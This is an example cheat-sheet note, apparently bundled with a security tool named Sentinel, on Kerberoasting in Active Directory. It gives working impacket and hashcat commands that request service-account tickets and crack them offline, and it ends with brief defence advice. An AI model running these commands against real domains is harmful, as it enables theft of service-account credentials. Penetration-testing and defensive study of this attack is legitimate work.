<!-- EXAMPLE NOTE shipped with Sentinel. Replace or delete; add your own notes under data/notes/. -->
# Kerberoasting (example note)

Request service tickets for accounts with an SPN, then crack them offline.

## Enumerate and request tickets

From a Linux box with valid domain creds:

```
impacket-GetUserSPNs -request -dc-ip 10.0.0.5 CORP.LOCAL/user:Password1 -outputfile hashes.kerberoast
```

## Crack

TGS-REP hashes (RC4, etype 23) are hashcat mode 13100:

```
hashcat -m 13100 hashes.kerberoast rockyou.txt
```

AES tickets use mode 19700 (AES256) / 19600 (AES128).

## Defence notes

Use long random service account passwords or gMSAs; alert on bursts of 4769 events with RC4.
